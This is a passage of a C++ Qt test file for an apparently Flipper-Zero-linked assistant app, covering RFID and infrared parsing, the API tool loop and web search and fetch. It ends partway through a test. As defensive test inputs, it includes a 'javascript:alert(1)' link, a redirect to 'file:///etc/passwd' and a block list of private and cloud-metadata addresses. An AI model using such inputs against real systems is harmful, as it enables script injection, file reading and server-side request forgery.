#include <QBuffer>
#include <QDir>
#include <QFile>
#include <QJsonDocument>
#include <QSignalSpy>
#include <QTcpServer>
#include <QTcpSocket>
#include <QTemporaryDir>
#include <QtTest>

#include "analysis.h"
#include "backend.h"
#include "events.h"
#include "brain.h"
#include "captures.h"
#include "chirp.h"
#include "ducker.h"
#include "flipper.h"
#include "lcd.h"
#include "notes.h"
#include "project.h"
#include "sandbox.h"
#include "scope.h"
#include "spotify.h"
#include "terminal.h"
#include "theme.h"
#include "translator.h"
#include "voice.h"
#include "wake.h"
#include "websearch.h"

// Stands in for the Flipper's serial port: answers each command the way the
// CLI does, with the echo, the output, and the prompt. Commands that run
// until interrupted hold their output until Ctrl+C arrives.
class FakePort : public QIODevice {
    Q_OBJECT

public:
    QHash<QString, QString> replies;
    QStringList streaming; // commands that only end on Ctrl+C
    QStringList written;

    FakePort() { open(QIODevice::ReadWrite); }
    qint64 bytesAvailable() const override { return m_pending.size() + QIODevice::bytesAvailable(); }

protected:
    qint64 readData(char *data, qint64 size) override {
        const QByteArray chunk = m_pending.left(size);
        memcpy(data, chunk.constData(), chunk.size());
        m_pending.remove(0, chunk.size());
        return chunk.size();
    }
    qint64 writeData(const char *data, qint64 size) override {
        const QByteArray bytes(data, size);
        if (m_rpc) {
            // Binary from here: a start-stream request gets a frame back,
            // a stop request returns the port to the CLI.
            if (bytes.size() > 1000) {
                written << "<banner>"; // a frame for the virtual display
            } else if (bytes.size() < 3) {
                // Not a message: a Flipper in RPC ignores stray text.
            } else if (bytes == Flipper::rpcMessage(quint32(quint8(bytes[2])), 20)) {
                written << "<stream>";
                respondBytes(frameMessage(screen));
            } else if (bytes.startsWith(Flipper::rpcMessage(quint32(quint8(bytes[2])), 19))) {
                written << "<stop>";
                m_rpc = false;
            }
            return size;
        }
        if (bytes == "\x03") {
            written << "^C";
            m_typing = false;
            respond("\r\n>: ");
            return size;
        }
        if (m_typing) {
            // Text for a command that is waiting for it: echoed, no prompt.
            typed += bytes;
            respondBytes(bytes);
            return size;
        }
        const QString command = QString::fromUtf8(bytes).trimmed();
        written << command;
        m_typing = streaming.contains(command);
        if (command == "start_rpc_session") {
            m_rpc = true;
            respond("start_rpc_session\r\n");
            return size;
        }
        QString output = command + "\r\n" + replies.value(command);
        if (!streaming.contains(command))
            output += "\r\n>: ";
        respond(output);
        return size;
    }

public:
    QByteArray screen = QByteArray(1024, '\0');
    void startInRpc() { m_rpc = true; }
    QByteArray typed;

    // A PB.Main carrying a gui_screen_frame, as the Flipper frames it.
    static QByteArray frameMessage(const QByteArray &pixels) {
        const QByteArray frame = QByteArray::fromHex("0a8008") + pixels;                 // ScreenFrame.data
        const QByteArray main = QByteArray::fromHex("0801b2018308") + frame;             // command_id, field 22
        return QByteArray::fromHex("8908") + main;
    }

private:
    void respond(const QString &text) { respondBytes(text.toUtf8()); }
    void respondBytes(const QByteArray &bytes) {
        m_pending += bytes;
        QMetaObject::invokeMethod(this, &QIODevice::readyRead, Qt::QueuedConnection);
    }
    bool m_rpc = false;
    bool m_typing = false;
    QByteArray m_pending;
};

// Stands in for the Messages API: answers each POST with the next scripted
// body and keeps what it was sent.
class FakeClaude : public QTcpServer {
    Q_OBJECT

public:
    QList<QJsonObject> script;
    QList<QJsonObject> requests;
    QList<QByteArray> headers;
    // Answer as the real API does when asked to stream: server-sent events,
    // with tool input in pieces.
    bool stream = false;

    static QByteArray events(const QJsonObject &message) {
        QByteArray out;
        const auto send = [&out](const QJsonObject &event) {
            out += "event: " + event.value("type").toString().toUtf8() + "\ndata: "
                   + QJsonDocument(event).toJson(QJsonDocument::Compact) + "\n\n";
        };
        send({{"type", "message_start"}, {"message", QJsonObject{{"role", "assistant"}, {"content", QJsonArray()}}}});
        const QJsonArray content = message.value("content").toArray();
        for (int i = 0; i < content.size(); ++i) {
            QJsonObject block = content[i].toObject();
            const QString type = block.value("type").toString();
            QList<QJsonObject> deltas;
            if (type == "tool_use") {
                const QByteArray input = QJsonDocument(block.value("input").toObject()).toJson(QJsonDocument::Compact);
                block["input"] = QJsonObject();
                for (int at = 0; at < input.size(); at += 9)
                    deltas << QJsonObject{{"type", "input_json_delta"}, {"partial_json", QString::fromUtf8(input.mid(at, 9))}};
            } else if (type == "thinking") {
                deltas << QJsonObject{{"type", "signature_delta"}, {"signature", block.take("signature")}};
                block["signature"] = "";
            } else if (type == "text") {
                deltas << QJsonObject{{"type", "text_delta"}, {"text", block.take("text")}};
                block["text"] = "";
            }
            send({{"type", "content_block_start"}, {"index", i}, {"content_block", block}});
            for (const auto &delta : deltas)
                send({{"type", "content_block_delta"}, {"index", i}, {"delta", delta}});
            send({{"type", "content_block_stop"}, {"index", i}});
        }
        send({{"type", "message_delta"}, {"delta", QJsonObject{{"stop_reason", message.value("stop_reason")}}}});
        send({{"type", "message_stop"}});
        return out;
    }

    FakeClaude() {
        listen(QHostAddress::LocalHost);
        qputenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:" + QByteArray::number(serverPort()));
        qputenv("ANTHROPIC_API_KEY", "test-key");
        connect(this, &QTcpServer::newConnection, this, [this] {
            QTcpSocket *socket = nextPendingConnection();
            auto *buffer = new QByteArray;
            connect(socket, &QTcpSocket::disconnected, socket, [socket, buffer] { delete buffer; socket->deleteLater(); });
            connect(socket, &QTcpSocket::readyRead, this, [this, socket, buffer] {
                *buffer += socket->readAll();
                const int split = buffer->indexOf("\r\n\r\n");
                if (split < 0)
                    return;
                const QByteArray head = buffer->left(split);
                const int at = head.toLower().indexOf("content-length:");
                const int length = head.mid(at + 15, head.indexOf('\r', at) - at - 15).trimmed().toInt();
                if (buffer->size() < split + 4 + length)
                    return;
                headers << head;
                requests << QJsonDocument::fromJson(buffer->mid(split + 4, length)).object();
                buffer->clear();
                const QJsonObject next = script.isEmpty() ? QJsonObject() : script.takeFirst();
                const QByteArray body = stream ? events(next) : QJsonDocument(next).toJson();
                socket->write(QByteArray("HTTP/1.1 200 OK\r\nContent-Type: ") + (stream ? "text/event-stream" : "application/json")
                              + "\r\nConnection: close\r\nContent-Length: "
                              + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                socket->disconnectFromHost();
            });
        });
    }
    ~FakeClaude() override {
        qunsetenv("ANTHROPIC_BASE_URL");
        qunsetenv("ANTHROPIC_API_KEY");
    }

    static QJsonObject toolUse(const QString &id, const QString &name, const QJsonObject &input) {
        return {{"type", "tool_use"}, {"id", id}, {"name", name}, {"input", input}};
    }
    static QJsonObject message(const QJsonArray &content, const QString &stop) {
        return {{"role", "assistant"}, {"content", content}, {"stop_reason", stop}};
    }
};

class WexxyTests : public QObject {
    Q_OBJECT

private slots:
    // --- ducking other apps while listening ---

    void duckingLowersOnlyOtherPlayingApps()
    {
        const auto input = [](int index, const QJsonObject &properties, bool corked = false) {
            return QJsonObject{{"index", index}, {"corked", corked}, {"mute", false},
                               {"volume", QJsonObject{{"front-left", QJsonObject{{"value", 65536}}},
                                                      {"front-right", QJsonObject{{"value", 32768}}}}},
                               {"properties", properties}};
        };
        const QJsonArray inputs{
            input(1, {{"application.name", "Spotify"}}),
            input(2, {{"application.process.id", "4242"}}),
            input(3, {{"application.name", "wexxy"}}),
            input(4, {{"application.name", "Firefox"}}, true),
        };
        const QList<Ducker::Stream> streams = Ducker::others(inputs, 4242, "wexxy");
        QCOMPARE(streams.size(), 1);
        QCOMPARE(streams[0].index, 1);
        QCOMPARE(streams[0].volumes, (QList<int>{65536, 32768}));
    }

    // --- chirp voice ---

    void syllablesSplitOnVowelGroups()
    {
        QCOMPARE(Chirp::syllables("hello"), QStringList({"hell", "o"}));
        QCOMPARE(Chirp::syllables("string"), QStringList({"string"}));
        QCOMPARE(Chirp::syllables("dolphin"), QStringList({"dolph", "in"}));
        QCOMPARE(Chirp::syllables("ooh"), QStringList({"ooh"}));
        QVERIFY(Chirp::syllables("...").isEmpty());
    }

    void oneBlipPerSyllable()
    {
        const auto voice = Chirp::render("Hello there", "happy");
        QCOMPARE(voice.blips.size(), 4); // hell-o ther-e
        QCOMPARE(voice.blips[0].lengthMs, 60);
        QCOMPARE(voice.pcm.size() % 2, 0);
        QVERIFY(voice.durationMs > 4 * 60);
        // The bubble has typed the whole line by the last blip.
        QCOMPARE(voice.blips.last().revealChars, 11);
        QCOMPARE(voice.blips[1].revealChars, 5);
    }

    void punctuationRests()
    {
        const auto gap = [](const QString &line) {
            const auto voice = Chirp::render(line, "teaching");
            return voice.blips[1].startMs - (voice.blips[0].startMs + voice.blips[0].lengthMs);
        };
        const int plain = gap("ba ba");
        QCOMPARE(gap("ba, ba") - plain, 120 - 45);
        QCOMPARE(gap("ba. ba") - plain, 250 - 45);
        QCOMPARE(gap("ba! ba"), gap("ba. ba"));
    }

    void questionBendsTheLastSyllableUp()
    {
        const auto voice = Chirp::render("Is it a tag?", "happy");
        QCOMPARE(voice.blips.last().bendSemitones, 4.0);
        for (int i = 0; i < voice.blips.size() - 1; ++i)
            QCOMPARE(voice.blips[i].bendSemitones, 0.0);
    }

    void sameWordSameSound()
    {
        const auto first = Chirp::render("EM4100 tag", "excited");
        const auto second = Chirp::render("EM4100 tag", "excited");
        QCOMPARE(first.pcm, second.pcm);
        // Pitch stays within three semitones of the mood's base, plus the
        // excited rise.
        QVERIFY(first.blips[0].hz >= 1760 * std::pow(2.0, -3.0 / 12) - 0.01);
        QVERIFY(first.blips[0].hz <= 1760 * std::pow(2.0, 3.0 / 12) + 0.01);
    }

    void moodsShapeTheVoice()
    {
        QCOMPARE(Chirp::render("Let me think about that", "thinking").blips.size(), 1);
        const auto proud = Chirp::render("Yes", "proud");
        QCOMPARE(proud.blips.size(), 1 + 3); // the word, then the arpeggio
        QVERIFY(Chirp::render("", "happy").pcm.isEmpty());

        QString longLine;
        for (int i = 0; i < 60; ++i)
            longLine += "ba ";
        const auto capped = Chirp::render(longLine, "happy");
        QCOMPARE(capped.blips.size(), Chirp::MaxSyllables);
        QCOMPARE(capped.blips.last().revealChars, longLine.size());
    }

    // --- analysis ---

    void em4100RoundTrips()
    {
        const QByteArray data = QByteArray::fromHex("1A00C0FFEE");
        const QString frame = Analysis::em4100Frame(data);
        QCOMPARE(frame.size(), 64);
        QVERIFY(frame.startsWith("111111111"));
        // First nibble 0x1 = 0001, odd number of ones, so its parity is 1.
        QCOMPARE(frame.mid(9, 5), QString("00011"));

        QByteArray decoded;
        QVERIFY(Analysis::em4100Decode(frame, &decoded));
        QCOMPARE(decoded, data);

        QString corrupt = frame;
        corrupt[20] = corrupt[20] == '1' ? '0' : '1';
        QVERIFY(!Analysis::em4100Decode(corrupt, nullptr));
    }

    void rfidReadBecomesFacts()
    {
        const QJsonObject facts = Analysis::parseRfidRead(
            "rfid read\r\nReading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n");
        QCOMPARE(facts.value("protocol").toString(), QString("EM4100"));
        QCOMPARE(facts.value("raw_hex").toString(), QString("1A00C0FFEE"));
        const QJsonObject decoded = facts.value("decoded").toObject();
        QCOMPARE(decoded.value("customer_id").toString(), QString("1A"));
        QCOMPARE(decoded.value("card_id").toInt(), 12648430);
        QCOMPARE(decoded.value("card_id_hex").toString(), QString("00C0FFEE"));
        QCOMPARE(facts.value("bit_groups").toArray().size(), 13);

        QVERIFY(Analysis::parseRfidRead("rfid read\r\nReading RFID...\r\nPress Ctrl+C to abort\r\n").isEmpty());
        // A protocol we don't decode further still reports its raw bytes.
        const QJsonObject other = Analysis::parseRfidRead("H10301 0A1B2C\r\n");
        QCOMPARE(other.value("protocol").toString(), QString("H10301"));
        QVERIFY(!other.contains("decoded"));
    }

    void infraredPressBecomesFacts()
    {
        const QJsonObject facts = Analysis::parseIrReceive("ir rx\r\nReceiving INFRARED...\r\nNEC, A:0x04, C:0x08\r\n");
        QCOMPARE(facts.value("protocol").toString(), QString("NEC"));
        QCOMPARE(facts.value("decoded").toObject().value("command").toString(), QString("0x08"));
        QVERIFY(Analysis::parseIrReceive("Receiving INFRARED...").isEmpty());
    }

    // --- capture library ---

    void capturesAreStoredAndFound()
    {
        QTemporaryDir dir;
        Captures captures(dir.path());
        QVERIFY(captures.isOpen());
        const int rfid = captures.add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));
        const int infrared = captures.add(Analysis::infrared("NEC", 4, 8));
        QVERIFY(rfid > 0 && infrared > rfid);

        QCOMPARE(captures.get(rfid).value("data").toObject().value("raw_hex").toString(), QString("1A00C0FFEE"));
        QVERIFY(captures.get(999).isEmpty());
        QCOMPARE(captures.search("").size(), 2);
        QCOMPARE(captures.search("EM4100").size(), 1);
        QCOMPARE(captures.search("EM4100").at(0).toObject().value("capture_id").toInt(), rfid);
        QCOMPARE(captures.search("nothing like this").size(), 0);
    }

    // --- brain ---

    void respondIsValidated()
    {
        QString error;
        QVERIFY(Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "grumpy"}, {"line", "Hi!"}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", "  "}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", QString(161, 'a')}}, &error));
        // Byte cards must point at a capture rather than carry typed bytes.
        const QJsonObject bits{{"type", "bits"}, {"title", "Frame"}};
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}, {"cards", QJsonArray{bits}}}, &error));
        QVERIFY(error.contains("capture_id"));
    }

    void requestOffersRespondAndDropsTiers()
    {
        const QJsonArray tools{QJsonObject{{"name", "rfid_read"}, {"tier", "read"}, {"input_schema", QJsonObject()}}};
        const QJsonObject request = Brain::buildRequest("claude-opus-5-5", "system", tools, {});
        const QJsonArray offered = request.value("tools").toArray();
        QCOMPARE(offered.size(), 2);
        QVERIFY(!offered.at(0).toObject().contains("tier"));
        QCOMPARE(offered.at(1).toObject().value("name").toString(), QString("respond"));
        QVERIFY(!request.contains("tool_choice"));
        QVERIFY(!request.contains("temperature"));
    }

    void turnLoopsThroughToolsUntilRespond()
    {
        FakeClaude claude;
        claude.script << FakeClaude::message({QJsonObject{{"type", "thinking"}, {"thinking", ""}, {"signature", "sig"}},
                                              FakeClaude::toolUse("t1", "capture_search", {{"query", "EM4100"}})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "excited"}, {"line", "Found it!"}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        connect(&brain, &Brain::toolRequested, this, [&brain](const QString &id, const QString &name, const QJsonObject &) {
            QCOMPARE(name, QString("capture_search"));
            brain.provideToolResult(id, {{"ok", true}, {"data", QJsonObject{{"captures", QJsonArray()}}}});
        });
        brain.ask("what was that tag?", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(reply.value("line").toString(), QString("Found it!"));
        QVERIFY(!brain.busy());

        QCOMPARE(claude.requests.size(), 2);
        QVERIFY(claude.headers[0].toLower().contains("x-api-key: test-key"));
        QCOMPARE(claude.requests[0].value("model").toString(), QString("claude-opus-5-5"));
        // The second request replays the assistant turn unchanged, thinking
        // block included, followed by the tool's result.
        const QJsonArray messages = claude.requests[1].value("messages").toArray();
        QCOMPARE(messages.size(), 3);
        QCOMPARE(messages[1].toObject().value("content").toArray()[0].toObject().value("signature").toString(), QString("sig"));
        const QJsonObject result = messages[2].toObject().value("content").toArray()[0].toObject();
        QCOMPARE(result.value("type").toString(), QString("tool_result"));
        QCOMPARE(result.value("tool_use_id").toString(), QString("t1"));
        QCOMPARE(result.value("is_error").toBool(), false);

        // The next turn starts from a history where respond was answered too.
        claude.script << FakeClaude::message({FakeClaude::toolUse("t3", "respond", {{"mood", "happy"}, {"line", "Sure."}})}, "tool_use");
        reply = {};
        brain.ask("thanks", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(!reply.isEmpty());
        const QJsonArray later = claude.requests[2].value("messages").toArray();
        QCOMPARE(later.size(), 6);
        QCOMPARE(later[4].toObject().value("content").toArray()[0].toObject().value("tool_use_id").toString(), QString("t2"));
    }

    void streamedReplySpeaksBeforeItsCards()
    {
        QString mood, line;
        QVERIFY(!Brain::earlyLine("{\"mood\":\"happy\",\"line\":\"Almost th", &mood, &line));
        QVERIFY(Brain::earlyLine("{\"mood\":\"proud\",\"line\":\"It said \\\"hi\\\"!\",\"cards\":[{\"type\":\"kv\"", &mood, &line));
        QCOMPARE(mood, QString("proud"));
        QCOMPARE(line, QString("It said \"hi\"!"));
        QVERIFY(!Brain::earlyLine("{\"mood\":\"grumpy\",\"line\":\"No.\"}", &mood, &line));

        FakeClaude claude;
        claude.stream = true;
        const QJsonObject card{{"type", "note"}, {"title", "More"}, {"text", QString(400, 'x')}};
        claude.script << FakeClaude::message({QJsonObject{{"type", "thinking"}, {"thinking", ""}, {"signature", "sig"}},
                                              FakeClaude::toolUse("t1", "capture_search", {{"query", "fob"}})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "excited"}, {"line", "Found it!"},
                                                                                    {"cards", QJsonArray{card}}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        QStringList order;
        connect(&brain, &Brain::lineReady, this, [&order](const QString &, const QString &line) { order << "line:" + line; });
        connect(&brain, &Brain::responded, this, [&](const QJsonObject &input) { reply = input; order << "reply"; });
        connect(&brain, &Brain::toolRequested, this, [&brain](const QString &id, const QString &, const QJsonObject &input) {
            QCOMPARE(input.value("query").toString(), QString("fob")); // rebuilt from its pieces
            brain.provideToolResult(id, {{"ok", true}});
        });
        brain.ask("where is my fob?", {}, "status", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(order, QStringList({"line:Found it!", "reply"}));
        QCOMPARE(reply.value("cards").toArray().size(), 1);
        QCOMPARE(claude.requests[0].value("stream").toBool(), true);
        // The thinking block went back whole, signature and all.
        QCOMPARE(claude.requests[1].value("messages").toArray()[1].toObject().value("content").toArray()[0]
                     .toObject().value("signature").toString(), QString("sig"));
    }

    void aPausedSearchIsContinued()
    {
        FakeClaude claude;
        const QJsonObject search{{"type", "server_tool_use"}, {"id", "s1"}, {"name", "web_search"}, {"input", QJsonObject{{"query", "em4100"}}}};
        claude.script << FakeClaude::message({search}, "pause_turn")
                      << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "teaching"}, {"line", "Here."}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        const QJsonArray tools{QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}, {"max_uses", 3}}};
        brain.ask("look up em4100", tools, "status", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(claude.requests.size(), 2);
        // The server tool is passed through as given, and the paused turn is
        // sent back as it stood, with nothing added after it.
        QCOMPARE(claude.requests[0].value("tools").toArray()[0].toObject().value("type").toString(), QString("web_search_20260209"));
        const QJsonArray messages = claude.requests[1].value("messages").toArray();
        QCOMPARE(messages.size(), 2);
        QCOMPARE(messages[1].toObject().value("content").toArray()[0].toObject().value("type").toString(), QString("server_tool_use"));
    }

    void plainTextIsRetriedOnceThenConfused()
    {
        FakeClaude claude;
        const QJsonObject chatter = FakeClaude::message({QJsonObject{{"type", "text"}, {"text", "Hello!"}}}, "end_turn");
        claude.script << chatter << chatter;
        Brain brain;
        QString mood;
        connect(&brain, &Brain::failed, this, [&mood](const QString &failedMood, const QString &) { mood = failedMood; });
        brain.ask("hi", {}, "Flipper: not connected", "English");
        QTRY_COMPARE(mood, QString("confused"));
        QCOMPARE(claude.requests.size(), 2);
        QVERIFY(!brain.busy());

        // The failed turn left nothing behind, so the next one is clean.
        claude.script << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "happy"}, {"line", "Hi!"}})}, "tool_use");
        bool responded = false;
        connect(&brain, &Brain::responded, this, [&responded] { responded = true; });
        brain.ask("hi again", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(responded);
        QCOMPARE(claude.requests[2].value("messages").toArray().size(), 1);
    }

    void localRequestLeavesOutWhatOnlyClaudeKnows()
    {
        const QJsonArray tools{QJsonObject{{"name", "rfid_read"}, {"tier", "read"}, {"input_schema", QJsonObject()}},
                               QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}, {"max_uses", 3}}};
        const QJsonObject request = Brain::buildRequest("gemma4:26b", "system", tools, {}, true);
        const QJsonArray offered = request.value("tools").toArray();
        QCOMPARE(offered.size(), 2);
        QCOMPARE(offered.at(0).toObject().value("name").toString(), QString("rfid_read"));
        QCOMPARE(offered.at(1).toObject().value("name").toString(), QString("respond"));
        QVERIFY(!offered.at(1).toObject().contains("eager_input_streaming"));
        QVERIFY(!request.contains("output_config"));
        QVERIFY(!request.contains("fallbacks"));
        QCOMPARE(request.value("model").toString(), QString("gemma4:26b"));
    }

    void webSearchReadsAResultsPage()
    {
        const QString page =
            "<div class=\"result result--ad\"><h2><a rel=\"nofollow\" class=\"result__a\" "
            "href=\"//duckduckgo.com/y.js?ad_domain=shop.example&amp;u3=x\">Buy tags</a></h2>"
            "<a class=\"result__snippet\" href=\"#\">An advert.</a></div>"
            "<div class=\"result\"><h2><a rel=\"nofollow\" class=\"result__a\" "
            "href=\"//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fem4100%3Fa%3D1%26b%3D2&amp;rut=abc\">"
            "<span class=\"result__type\">PDF</span> EM4100 &amp; friends</a></h2>"
            "<a class=\"result__snippet\" href=\"#\">A <b>read-only</b>\n   125&nbsp;kHz tag.</a></div>"
            "<div class=\"result\"><h2><a class=\"result__a\" href=\"javascript:alert(1)\">Bad</a></h2></div>"
            "<div class=\"result\"><h2><a class=\"result__a\" href=\"https://plain.example/page\">No snippet</a></h2></div>";
        const QJsonArray results = WebSearch::parse(page);
        QCOMPARE(results.size(), 2);
        QCOMPARE(results[0].toObject().value("title").toString(), QString("PDF EM4100 & friends"));
        QCOMPARE(results[0].toObject().value("url").toString(), QString("https://example.com/em4100?a=1&b=2"));
        QCOMPARE(results[0].toObject().value("snippet").toString(), QString("A read-only 125 kHz tag."));
        QCOMPARE(results[1].toObject().value("url").toString(), QString("https://plain.example/page"));
        QCOMPARE(results[1].toObject().value("snippet").toString(), QString());

        // Never more than the model is promised, and never a long title.
        QString many;
        for (int i = 0; i < 20; ++i)
            many += QString("<a class=\"result__a\" href=\"https://example.com/%1\">%2</a>").arg(i).arg(QString(500, 'x'));
        const QJsonArray capped = WebSearch::parse(many);
        QCOMPARE(capped.size(), int(WebSearch::MaxResults));
        QCOMPARE(capped[0].toObject().value("title").toString().size(), int(WebSearch::MaxTitle));
    }

    void webSearchAsksTheSearchEngine()
    {
        // A results page served from here, standing in for the search engine.
        QTcpServer engine;
        QVERIFY(engine.listen(QHostAddress::LocalHost));
        QByteArray body = "<a class=\"result__a\" href=\"https://example.com/a\">Found it</a>"
                          "<a class=\"result__snippet\" href=\"#\">The answer.</a>";
        QList<QByteArray> asked;
        connect(&engine, &QTcpServer::newConnection, this, [&] {
            QTcpSocket *socket = engine.nextPendingConnection();
            connect(socket, &QTcpSocket::disconnected, socket, &QObject::deleteLater);
            connect(socket, &QTcpSocket::readyRead, this, [&, socket] {
                const QByteArray head = socket->readAll();
                asked << head.left(head.indexOf("\r\n"));
                socket->write("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: close\r\nContent-Length: "
                              + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                socket->disconnectFromHost();
            });
        });
        WebSearch search(QString("http://127.0.0.1:%1/html/").arg(engine.serverPort()));
        QList<QJsonObject> replies;
        const auto keep = [&replies](const QJsonObject &reply) { replies << reply; };

        search.search({{"query", "  "}}, keep);
        QCOMPARE(replies.size(), 1);
        QCOMPARE(replies[0].value("error").toObject().value("code").toString(), QString("bad_args"));
        QVERIFY(asked.isEmpty());

        search.search({{"query", " em4100  pinout & timing "}}, keep);
        QTRY_COMPARE(replies.size(), 2);
        QCOMPARE(asked.size(), 1);
        QCOMPARE(asked[0], QByteArray("GET /html/?q=em4100%20pinout%20%26%20timing HTTP/1.1"));
        QVERIFY(replies[1].value("ok").toBool());
        const QJsonObject data = replies[1].value("data").toObject();
        QCOMPARE(data.value("query").toString(), QString("em4100 pinout & timing"));
        QCOMPARE(data.value("results").toArray().size(), 1);
        QCOMPARE(data.value("results").toArray()[0].toObject().value("snippet").toString(), QString("The answer."));

        // A challenge page instead of results is a failure, not "nothing found".
        body = "<form id=\"challenge-form\" action=\"//duckduckgo.com/anomaly.js\"></form>";
        search.search({{"query", "again"}}, keep);
        QTRY_COMPARE(replies.size(), 3);
        QCOMPARE(replies[2].value("error").toObject().value("code").toString(), QString("blocked"));

        // Three searches a turn, as on Claude's servers; a new turn starts over.
        body = "<p>No results.</p>";
        search.search({{"query", "third"}}, keep);
        QTRY_COMPARE(replies.size(), 4);
        QVERIFY(replies[3].value("ok").toBool());
        QVERIFY(replies[3].value("data").toObject().value("results").toArray().isEmpty());
        search.search({{"query", "fourth"}}, keep);
        QCOMPARE(replies.size(), 5);
        QCOMPARE(replies[4].value("error").toObject().value("code").toString(), QString("limit"));
        QCOMPARE(asked.size(), 3);
        search.startTurn();
        search.search({{"query", "fifth"}}, keep);
        QTRY_COMPARE(replies.size(), 6);
        QCOMPARE(asked.size(), 4);
    }

    void aWebPageBecomesPlainText()
    {
        QString title;
        const QString text = WebSearch::pageText(
            "<html><head><title> EM4100 &amp; you </title><style>p { color: red }</style>"
            "<script>var secret = 'not shown';</script></head><body><!-- hidden note -->"
            "<h1>Reading   tags</h1><p>The tag sends <b>64 bits</b>.</p><script>alert('x')</script>"
            "<noscript>Turn JavaScript on</noscript><p>Second<br>paragraph.<img src=\"a.png\"></p>"
            "<svg><text>drawn</text></svg></body></html>", &title);
        QCOMPARE(title, QString("EM4100 & you"));
        QVERIFY(text.contains("Reading tags"));
        QVERIFY(text.contains("The tag sends 64 bits."));
        QVERIFY(text.contains("Second\nparagraph."));
        for (const char *unseen : {"secret", "alert", "color", "hidden note", "JavaScript", "drawn", "EM4100"})
            QVERIFY2(!text.contains(unseen), unseen);
        QVERIFY(!text.contains("\n\n\n"));
        QVERIFY(!text.contains(QChar(0xfffc)));

        // Menus and footers don't eat the few thousand characters he gets.
        const QString article = QString("The EM4100 is a read-only tag. ").repeated(20).trimmed();
        const QString site = "<body><nav><a href=\"/\">Home</a><a href=\"/shop\">Shop</a></nav><header>Big Site</header>"
                             "<main><aside>Related links</aside><h1>Tags</h1><p>" + article + "</p></main>"
                             "<footer>Copyright</footer></body>";
        QCOMPARE(WebSearch::pageText(site), QString("Tags\n" + article));
        // No <main>: the navigation still goes.
        QString plainSite = site;
        plainSite.replace("main>", "div>").replace("<main", "<div");
        QCOMPARE(WebSearch::pageText(plainSite), QString("Related links\nTags\n" + article).remove("Related links\n"));
        // A page that is only a menu is still read rather than called empty.
        QCOMPARE(WebSearch::pageText("<body><nav>Home Shop</nav></body>"), QString("Home Shop"));
    }

    void addressesAtHomeAreNotFetched()
    {
        for (const char *address : {"127.0.0.1", "127.8.9.1", "10.0.0.5", "172.16.3.4", "192.168.1.1", "169.254.169.254",
                                    "100.100.100.100", "0.0.0.0", "::1", "::", "fe80::1", "fd00::1", "::ffff:192.168.1.1",
                                    "::ffff:127.0.0.1", "224.0.0.1", "255.255.255.255"})
            QVERIFY2(WebSearch::isPrivate(QHostAddress(QString(address))), address);
        for (const char *address : {"1.1.1.1", "93.184.216.34", "172.32.0.1", "2606:4700:4700::1111", "::ffff:8.8.8.8"})
            QVERIFY2(!WebSearch::isPrivate(QHostAddress(QString(address))), address);
    }

    void webFetchReadsOnlyWhatHeWasGiven()
    {
        // A small web, served from here.
        QTcpServer site;
        QVERIFY(site.listen(QHostAddress::LocalHost));
        const QString base = QString("http://127.0.0.1:%1").arg(site.serverPort());
        QString longText;
        for (int i = 0; i < 400; ++i)
            longText += QString("Line %1 of the long page, with a little padding.\n").arg(i);
        QStringList asked;
        connect(&site, &QTcpServer::newConnection, this, [&] {
            QTcpSocket *socket = site.nextPendingConnection();
            connect(socket, &QTcpSocket::disconnected, socket, &QObject::deleteLater);
            connect(socket, &QTcpSocket::readyRead, this, [&, socket] {
                const QByteArray head = socket->readAll();
                const QString path = QString::fromUtf8(head.left(head.indexOf("\r\n"))).section(' ', 1, 1);
                asked << path;
                QByteArray status = "200 OK", type = "text/html; charset=utf-8", body, extra;
                if (path == "/page") body = "<html><head><title>The page</title></head><body><p>Hello from the page.</p></body></html>";
                else if (path == "/moved") { status = "302 Found"; extra = "Location: /page\r\n"; }
                else if (path == "/loop") { status = "302 Found"; extra = "Location: /loop\r\n"; }
                else if (path == "/away") { status = "302 Found"; extra = "Location: file:///etc/passwd\r\n"; }
                else if (path == "/long") { type = "text/plain"; body = longText.toUtf8(); }
                else if (path == "/latin") { type = "text/plain; charset=iso-8859-1"; body = "sm\xf8rrebr\xf8""d"; }
                else if (path == "/image") { type = "image/png"; body = "\x89PNG"; }
                else if (path == "/doc.pdf") { type = "application/pdf"; body = "%PDF-1.7 pretend"; }
                else if (path == "/blank") body = "<html><body><script>render()</script></body></html>";
                else { status = "404 Not Found"; body = "nope"; }
                socket->write("HTTP/1.1 " + status + "\r\nContent-Type: " + type + "\r\n" + extra
                              + "Connection: close\r\nContent-Length: " + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                socket->disconnectFromHost();
            });
        });

        WebSearch web("http://127.0.0.1:1/unused");
        QList<QJsonObject> replies;
        const auto keep = [&replies](const QJsonObject &reply) { replies << reply; };
